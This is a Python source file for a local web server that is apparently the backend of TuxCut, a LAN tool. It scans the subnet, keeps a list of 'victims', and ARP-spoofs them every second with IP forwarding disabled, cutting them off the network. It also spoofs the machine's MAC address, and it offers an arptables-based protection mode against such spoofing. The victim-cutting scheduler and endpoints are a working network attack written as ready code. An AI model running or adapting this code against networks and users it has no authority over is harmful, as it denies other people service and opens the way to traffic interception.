import sys
import datetime as dt
import json
import atexit
import threading
from setproctitle import setproctitle
import logging
import subprocess as sp
import netifaces
from scapy.all import *
from bottle import route, run
from bottle import request, response

from apscheduler.schedulers.background import BackgroundScheduler
from apscheduler.triggers.interval import IntervalTrigger

from utils import logger
from utils import (
    get_default_gw, get_my, get_hostname, generate_mac,
    enable_ip_forward, disable_ip_forward, arp_spoof, arp_unspoof,
    is_valid_ip, is_valid_mac, is_valid_iface
)

setproctitle('tuxcut-server')
victims = list()
victims_lock = threading.Lock()


def attack_victims():
    with victims_lock:
        if not victims:
            return
        targets = [dict(v) for v in victims]

    disable_ip_forward()
    for victim in targets:
        try:
            arp_spoof(victim)
        except Exception as e:
            logger.error("Error spoofing victim %s: %s", victim.get('ip'), e)


scheduler = BackgroundScheduler()
scheduler.start()
scheduler.add_job(
    func=attack_victims,
    trigger=IntervalTrigger(seconds=1),
    id='arp_attack_job',
    name='ARP Spoofing the victim list',
    replace_existing=True)


# Shut down the scheduler and restore victim connections when exiting
def on_server_exit():
    logger.info('TuxCut server is stopping...')
    try:
        scheduler.shutdown(wait=False)
    except Exception:
        pass

    with victims_lock:
        targets = list(victims)
        victims.clear()

    for victim in targets:
        try:
            arp_unspoof(victim)
        except Exception as e:
            logger.error("Error un-spoofing victim %s on exit: %s", victim.get('ip'), e)

    enable_ip_forward()
    logger.info('TuxCut server stopped')


atexit.register(on_server_exit)


@route('/status')
def server_status():
    """
    check if server is running
    """
    response.headers['Content-Type'] = 'application/json'

    return json.dumps({
        'status': 'success',
        'msg': 'TuxCut server is running'
    })


@route('/my/<iface>')
def get_my_info(iface):
    """
    find the IP and MAC addresses for the given interface
    """
    response.headers['Content-Type'] = 'application/json'

    if not is_valid_iface(iface):
        return json.dumps({
            'status': 'error',
            'msg': 'Invalid interface name'
        })

    my = get_my(iface)

    return json.dumps({
        'status': 'success',
        'my': my
    })


@route('/gw')
def get_gw():
    """
    Get the default gw ip address with the iface
    """
    response.headers['Content-Type'] = 'application/json'
    gw = get_default_gw()
    if gw and gw.get('ip'):
        return json.dumps({
            'status': 'success',
            'gw': gw
        })
    else:
        logger.info('No valid internet Connection')
        return json.dumps({
            'status': 'error',
            'msg': 'This computer is not connected'
        })


@route('/scan/<gw_ip>')
def scan(gw_ip):
    response.headers['Content-Type'] = 'application/json'

    if not is_valid_ip(gw_ip):
        return json.dumps({
            'result': {
                'status': 'error',
                'msg': 'Invalid IP address'
            }
        })

    live_hosts = list()
    logger.info('Start scanning {}'.format(gw_ip))
    try:
        ans, unans = arping('{}/24'.format(gw_ip), verbose=False, timeout=2)
        for i in range(0, len(ans)):
            live_hosts.append({
                'ip': ans[i][1].psrc,
                'mac': ans[i][1].hwsrc,
                'hostname': get_hostname(ans[i][1].psrc)
            })
        logger.info('live hosts: {}'.format(live_hosts))
        return json.dumps({
            'result': {
                'status': 'success',
                'hosts': live_hosts
            }
        })
    except Exception as e:
        logger.error("Scan failed: %s", e, exc_info=True)
        return json.dumps({
            'result': {
                'status': 'error',
                'msg': str(e)
            }
        })


@route('/protect', method='POST')
def enable_protection():
    response.headers['Content-Type'] = 'application/json'

    gw_ip = request.forms.get('ip')
    gw_mac = request.forms.get('mac')

    if not is_valid_ip(gw_ip) or not is_valid_mac(gw_mac):
        return json.dumps({
            'status': 'error',
            'msg': 'Invalid gateway IP or MAC address'
        })

    try:
        sp.run(['arptables', '-F'], check=True, capture_output=True)
        sp.run(['arptables', '-P', 'INPUT', 'DROP'], check=True, capture_output=True)
        sp.run(['arptables', '-P', 'OUTPUT', 'DROP'], check=True, capture_output=True)
        sp.run(['arptables', '-A', 'INPUT', '-s', gw_ip, '--source-mac', gw_mac, '-j', 'ACCEPT'], check=True, capture_output=True)
        sp.run(['arptables', '-A', 'OUTPUT', '-d', gw_ip, '--destination-mac', gw_mac, '-j', 'ACCEPT'], check=True, capture_output=True)
        sp.run(['arp', '-s', gw_ip, gw_mac], check=True, capture_output=True)
        return json.dumps({
            'status': 'success',
            'msg': 'Protection Enabled'
        })
    except Exception as e:
        logger.error("Failed to enable protection: %s", e, exc_info=True)
        return json.dumps({
            'status': 'error',
            'msg': str(e)
        })


@route('/unprotect')
def disable_protection():
    response.headers['Content-Type'] = 'application/json'
    try:
        sp.run(['arptables', '-P', 'INPUT', 'ACCEPT'], check=True, capture_output=True)
        sp.run(['arptables', '-P', 'OUTPUT', 'ACCEPT'], check=True, capture_output=True)
        sp.run(['arptables', '-F'], check=True, capture_output=True)
        return json.dumps({
            'status': 'success',
            'msg': 'Protection Disabled'
        })
    except Exception as e:
        logger.error("Failed to disable protection: %s", e, exc_info=True)
        return json.dumps({
            'status': 'error',
            'msg': str(e)
        })


@route('/cut', method='POST')
def add_to_victims():
    response.headers['Content-Type'] = 'application/json'

    new_victim = request.json
    if not isinstance(new_victim, dict) or not is_valid_ip(new_victim.get('ip')) or not is_valid_mac(new_victim.get('mac')):
        return json.dumps({
            'status': 'error',
            'msg': 'Invalid victim data'
        })

    with victims_lock:
        if not any(v.get('ip') == new_victim['ip'] for v in victims):
            victims.append(new_victim)

    return json.dumps({
        'status': 'success',
        'msg': 'new victim add'
    })


@route('/resume', method='POST')
def resume_victim():
    response.headers['Content-Type'] = 'application/json'

    victim = request.json
    if not isinstance(victim, dict) or not is_valid_ip(victim.get('ip')) or not is_valid_mac(victim.get('mac')):
        return json.dumps({
            'status': 'error',
            'msg': 'Invalid victim data'
        })

    with victims_lock:
        victims[:] = [v for v in victims if v.get('ip') != victim.get('ip')]

    arp_unspoof(victim)

    return json.dumps({
        'status': 'success',
        'msg': 'victim resumed'
    })


@route('/change-mac/<iface>')
def change_mac(iface):
    response.headers['Content-Type'] = 'application/json'

    if not is_valid_iface(iface):
        return json.dumps({
            'result': {
                'status': 'failed',
                'msg': 'Invalid interface name'
            }
        })

    logger.info('Changing MAC Address for interface {}'.format(iface))
    new_MAC = generate_mac()
    try:
        # Try modern iproute2 first, fall back to ifconfig
        res = sp.run(['ip', 'link', 'set', 'dev', iface, 'down'], capture_output=True)
        if res.returncode == 0:
            sp.run(['ip', 'link', 'set', 'dev', iface, 'address', new_MAC], check=True, capture_output=True)
            sp.run(['ip', 'link', 'set', 'dev', iface, 'up'], check=True, capture_output=True)
        else:
            sp.run(['ifconfig', iface, 'down'], check=True, capture_output=True)
            sp.run(['ifconfig', iface, 'hw', 'ether', new_MAC], check=True, capture_output=True)
            sp.run(['ifconfig', iface, 'up'], check=True, capture_output=True)

        logger.info('MAC Address for interface {} Changed to {}'.format(iface, new_MAC))
        return json.dumps({
            'result': {
                'status': 'success',
                'mac': new_MAC
            }
        })
    except Exception as e:
        logger.error("Failed to change MAC for interface %s: %s", iface, e, exc_info=True)
        return json.dumps({
            'result': {
                'status': 'failed',
                'msg': str(e)
            }
        })


if __name__ == '__main__':
    run(host='127.0.0.1', port=8013, reloader=True)
    logger.info('TuxCut server successfully started')

